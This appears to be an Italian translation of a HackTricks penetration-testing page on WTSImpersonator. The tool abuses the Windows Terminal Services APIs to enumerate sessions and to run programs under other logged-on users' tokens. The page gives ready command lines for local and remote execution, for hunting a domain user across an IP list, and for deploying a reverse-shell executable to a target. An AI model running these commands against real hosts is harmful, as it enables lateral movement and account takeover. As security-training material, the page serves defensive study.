# <span class="translation-source-anchor" id="wts-impersonator"></span>Imitatore WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, di Omri Baso, usa le API di Windows Terminal Services esposte tramite la named pipe RPC `\\pipe\LSM_API_service` per enumerare le sessioni con accesso effettuato e avviare un processo con il token di un utente selezionato. Supporta l'enumerazione e l'esecuzione locali, oltre ai flussi di lavoro remoti basati su servizi.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Funzionalità principali

Il flusso di esecuzione locale usa la seguente sequenza di API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Moduli e utilizzo

- **Enumerare gli utenti:** lo strumento può enumerare le sessioni su un host locale o remoto.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - In modalità remota, specificare un indirizzo IP o un nome host:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Eseguire comandi:** i moduli `exec` e `exec-remote` richiedono un contesto di servizio. Microsoft specifica che `WTSQueryUserToken` richiede che il chiamante venga eseguito come `LocalSystem` con il privilegio `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Esecuzione di comandi locali:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec può avviare un prompt dei comandi `LocalSystem` per i test:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Esecuzione di comandi remoti:** la modalità remota crea un servizio sul sistema di destinazione seguendo un flusso di lavoro simile a PsExec e richiede quindi i diritti necessari per installare e avviare il servizio.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Ricerca di utenti:** il modulo `user-hunter` cerca nell'elenco di host una sessione appartenente all'utente specificato e tenta di eseguire il programma fornito nel relativo contesto.<sup>[[1]](#references)</sup>
  - Esempio di utilizzo:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: funzione `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
